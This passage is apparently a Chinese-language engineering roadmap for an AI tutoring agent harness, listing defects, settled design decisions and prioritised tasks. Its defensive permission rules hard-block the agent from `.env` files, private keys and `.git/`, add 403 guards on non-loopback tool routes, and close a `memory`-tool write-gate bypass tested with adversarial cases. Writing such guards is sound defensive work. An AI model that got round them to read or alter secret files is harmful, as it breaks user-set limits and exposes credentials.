| `D-03` | `instructions.py`、`permissions.py`、`plan_state.py` 当前均 **0 处导入**；`ApproveIn`（[api/chat.py:1637](../../backend/app/api/chat.py#L1637)）仅 `{call_id, allow}`；原 11.2 节与 `KW-181` 存在「阶段 5 vs 拟删除」口径冲突 | **正式消除冲突（ADR 0006）**：`plan_state.py`（`D.6`）升格纳入 **Phase 2**，与 D.1/D.4 一同接入主循环；作为末尾检查点锚点护住静态前缀，日常单问隐身、3 步+任务顶部轻量折叠展示并支持跨端及压缩续跑 | Phase 2 |
| `D-04` | [project_workspace.py:25](../../backend/app/harness/project_workspace.py#L25) 将 `active_project_workspace` 存全局 `settings`，跨会话共享；`edit_project_file` 弹出普通确认框；仅拦截 `.git/config` 未拦整个 `.git/`；`tutor`/`quiz` 未锁定磁盘工程写入 | **按 ADR 0003 落地单会话工程模式隔离**：`active_project_workspace` 迁入单次工程会话 `session.meta`；修改用户勾选文件前先出直观红绿差异对比卡确认写盘（附本会话放行项与一键撤回）；硬屏蔽 `.env`、私钥与全 `.git/`；`tutor`/`quiz`/`reading` 硬禁用磁盘工程修改 | Phase 2 |
| `D-05` | [seed.py:7-31,246](../../backend/app/harness/seed.py#L7-L31) `DEFAULT_SETTINGS` 遗漏 `daily_usd_limit`/`daily_call_limit`/`aux_use_paid_model` 致 `PUT /api/harness/settings` 静默丢弃预算字段；前端回退 `context_budget: 24000` 与 `seed.py:9`（`16000`）失配 | 补齐 `seed.DEFAULT_SETTINGS`、统一双端默认 `16000` 并落入双轨预算校验；补齐 `max_steps` 前后端 `1–16` 钳位 | Phase 2 |
| `D-06` | [chat_view.js:1827-1828](../../frontend/js/chat_view.js#L1827-L1828) 工具栏常驻渲染项目按钮；`studio_harness_panel.js:491` Layer 2 存 0 请求假通过文案；`memory` 工具存习惯改写旁路（`KW-094`） | 完成纯净学习态 UI 物理隔离、清除 Layer 2 虚假安全背书文案、封堵 `memory` 写前硬闸与收口 `_strict_schema` 可选字段合规 | Phase 2 |
| `D-07` | [main.py:59-74](../../backend/app/main.py#L59-L74) 对非回环 `/api/harness/code/check` 一刀切 403，且 `_SENSITIVE_LOCAL_PREFIXES` 漏列 `/api/harness/tools/`；内嵌代码题卡片已初步落地（`markdown.js:1340`） | 立即补入 `/api/harness/tools/` 本机回环 403 守卫（Phase 2）；Phase 4 接入配对加密信封后，允许已配对手机触发桌面隔离沙箱内的 `/api/harness/code/check`，沙箱外任意本机命令仍严格 403 | Phase 2 / 4 |
| `D-08` | 分步白板受 `seed.py:131` 4 句正文字数锁与互斥影响；习惯引擎仍为 `tools.py` 7 类 / `learner.py` 旧固定枚举 | 取消 4 句锁与技能互斥实现图文+深度推导+RAG `[n]`+内嵌代码题协奏；习惯卡对齐 5–8 受控槽位 + 统计规则注入 + 间隙云端提炼（详见 [11 号子方案](./11_AI_Agent预设、分学科习惯与文字表达规范.md)） | Phase 2 / 3 |

### 11.2 跨文档口径对齐结论（2026-12-13 已拍板消歧）

| 对齐主题 | 历史分歧说明 | 2026-12-13 唯一权威口径（已写入总架构 v6.0 与 ADR 0003/0006） |
|---|---|---|
| **`plan_state.py` 归属阶段** | 原 10 号方案排在阶段 5，旧 21 号 `KW-181` 曾写拟删或阶段 2C 处理 | **正式升格纳入 Phase 2（ADR 0006）**：作为对话历史末尾检查点锚点（零击穿冻结前缀），日常单问隐身、3 步+任务顶部轻量折叠，支持跨端及压缩断后续跑，彻底消除拟删与阶段 5 冲突 |
| **`eval_suite.py` 用例规模** | 旧文档曾混写「20 项」与「28 项」 | 当前实码基线为 **18 项离线 + 2 项真模型（共 20 项）**；Phase 2 扩充至 **`28+` 项离线确定性回归**（含 `plan_state`、白板多技能协同、红绿工程隔离与前缀 SHA-256 校验） |
| **工程工作区作用域** | 实码存于全局 `settings` | 按 **ADR 0003** 迁入单次「工程项目模式」对话 `session.meta`，修用户勾选文件前出红绿差异对比卡确认，硬屏蔽 `.env`/私钥/`.git/`，`tutor`/`quiz`/`reading` 禁用磁盘工程修改 |
| **配对远控沙箱权限** | 旧口径非回环对 `code/check` 一刀切 403 | 按 **ADR 0001 / ADR 0003**：未配对来源一律 403；完成扫码配对并持加密信封的手机可触发桌面隔离沙箱 `/api/harness/code/check`，沙箱外任意本机命令一律 403 |
| **`hybrid_bc` 工具数上限** | 决策写 `<12`、评测写 `<=10` | 基础协议核心工具 `<=10` 项，日常学习态含记忆工具总常驻 `<12` 项；单会话开启工程项目模式时按需升热 3–5 项项目工具 |
| **双端前端资产漂移** | `frontend/` 与 `mobile/www/` 存 7 文件漂移（`KW-144`） | 每次前端改动后执行 `mobile/build_apk.bat` 同步并跑 SHA-256 哈希门禁校验归零 |

### 11.3 按优先级排序的待办清单

| 优先级 | 编号 | 待办事项 | 涉及文件 | 可测量验收标准 |
|---|---|---|---|---|
| **P0 · Phase 2** | `P0-1` | 落地 **ADR 0006 `plan_state.py` 正式纳入 Phase 2**：接入 `update_plan`、`plan_update` SSE、顶部轻量折叠条（≥3 步显身、单问隐身）、末尾检查点锚点 `format_plan_anchor()` 与跨端/压缩续跑 | [plan_state.py](../../backend/app/harness/plan_state.py)、[agent.py](../../backend/app/harness/agent.py)、[api/chat.py](../../backend/app/api/chat.py)、[chat_view.js](../../frontend/js/chat_view.js) | 单问顶部零任务条、4 步任务正常渲染且压缩/同步后可续跑；静态 `system` 前缀 SHA-256 零变动 |
| **P0 · Phase 2** | `P0-2` | 落地 **ADR 0003 单会话工程模式隔离与红绿差异确认**：`active_project_workspace` 从全局 `settings` 迁至 `session.meta`；修改勾选文件先出红绿差异卡确认写盘（含本会话放行与一键撤回）；硬屏蔽 `.env`/私钥/`.git/`；在 `tutor`/`quiz`/`reading` 硬禁用磁盘工程改写；隐藏纯净学习态工程控件 | [project_workspace.py](../../backend/app/harness/project_workspace.py)、[permissions.py](../../backend/app/harness/permissions.py)、[prompts.py](../../backend/app/harness/prompts.py)、[project_panel.js](../../frontend/js/project_panel.js)、[chat_view.js](../../frontend/js/chat_view.js) | 会话间工程完全隔离；`tutor`/`quiz`/`reading` 与 `.git/`/`.env`/私钥 100% 拦截；未点确认卡前磁盘零改动 |
| **P0 · Phase 2** | `P0-3` | 接入 **D.1 `instructions.py`、D.2 `diagnostics.py`（`spill_id` + 写后语法诊断）、D.3（优雅收尾/三模式循环刹车/自适应思考）与 D.4 `permissions.py` 四层权限**；同步补齐全场景 `SCENARIO_SPECS`（含 `tutor`/`feynman`/`reading`）并消除 [api/media.py](../../backend/app/api/media.py) 等 `T1–T5` 旁路 | [agent.py](../../backend/app/harness/agent.py)、[tools.py](../../backend/app/harness/tools.py)、[assembler.py](../../backend/app/harness/assembler.py)、[api/media.py](../../backend/app/api/media.py)、[api/harness.py](../../backend/app/api/harness.py) | Phase 2 护栏新增 `>=25` 项单测全绿；全站 LLM 调用 100% 经 `assembler.py` 装配，零旁路残留 |
| **P0 · Phase 2** | `P0-4` | 修复 `seed.DEFAULT_SETTINGS` 缺失预算字段与前端 `context_budget` 回退值（`24000 → 16000`）；加固 `/api/harness/tools/` 本机回环限制；封堵 `memory` 工具绕过 `pinned` 与 L1 模式的写前硬闸（`KW-094`） | [seed.py](../../backend/app/harness/seed.py)、[main.py](../../backend/app/main.py)、[strategies.py](../../backend/app/memory/strategies.py)、[studio_harness_panel.js](../../frontend/js/studio_harness_panel.js) | 预算字段接口往返 100% 一致；非回环请求 `/api/harness/tools/*/run` 返 403；4 组记忆对抗用例全绿 |
| **P1 · Phase 2** | `P1-1` | 落地 **D.5 可观测性与 `eval_suite` 扩充至 `28+` 项**：新增 `GET /api/harness/doctor`、`GET /api/chat/sessions/{sid}/diagnostics`，在 `eval_suite.py` 补全 `plan_state`、白板多技能融合、工程红绿隔离、草稿箱拦截与 D.1–D.4 用例，并在开发者实验室提供一键评测入口 | [eval_suite.py](../../backend/app/harness/eval_suite.py)、[api/harness.py](../../backend/app/api/harness.py)、[api/chat.py](../../backend/app/api/chat.py)、[studio_harness_panel.js](../../frontend/js/studio_harness_panel.js) | `eval_suite.py` 离线 `28+` 项全部通过且 `<1.5s`；Doctor 7 大体检项全量返回 |
| **P1 · Phase 2** | `P1-2` | 清理 `KW-092` Layer 2 虚假沙箱试跑文案（L491），收口 `KW-089` `_strict_schema` 可选字段合规与 `max_steps` 前后端 `1–16` 强钳位 | [studio_harness_panel.js](../../frontend/js/studio_harness_panel.js)、[protocol.py](../../backend/app/harness/protocol.py)、[seed.py](../../backend/app/harness/seed.py) | Layer 2 零虚假背书文案；`max_steps` 越界自动钳位 `1..16`；Strict Schema 校验单测通过 |
| **P1 · Phase 4** | `P1-3` | 落地**配对手机加密信封远控沙箱 `/api/harness/code/check`**（保持沙箱外任意命令严格 403）与全量 `mobile/build_apk.bat` 资产哈希归零（`KW-144`） | [main.py](../../backend/app/main.py)、[api/harness.py](../../backend/app/api/harness.py)、[api/sync.py](../../backend/app/api/sync.py)、[build_apk.bat](../../mobile/build_apk.bat) | 持合法配对 `kwdev_*` 与加密信封可远控隔离沙箱验算代码，未配对与沙箱外路由 100% 返 403；双端文件哈希差为 0 |
| **P2 · Phase 4** | `P2-1` | 为 MCP `stdio` 连接引入轻量进程复用池与空闲回收机制，降低高频多步调用握手延迟（`KW-091` 剩余缺口） | [mcp_client.py](../../backend/app/harness/mcp_client.py) | 同一 `stdio` 服务器连续 2 次 `tools/call` 第 2 次免重复握手，延迟下降 `>=50%`，空闲自动回收无僵尸进程 |
| **P2 · Phase 5** | `P2-2` | Phase 5 按需落地 D.7 `ask_user_question` 回合内结构化澄清与 D.8 `subagents.py` 并行专家子代理（`max_depth=1`）及任务取消接口 | [agent.py](../../backend/app/harness/agent.py)、`backend/app/harness/subagents.py`（规划新建）、[api/harness.py](../../backend/app/api/harness.py) | 并发 3 个隔离角色子会话耗时小于串行 60%，支持取消且 `max_depth=1` 嵌套测试拦截率 100% |
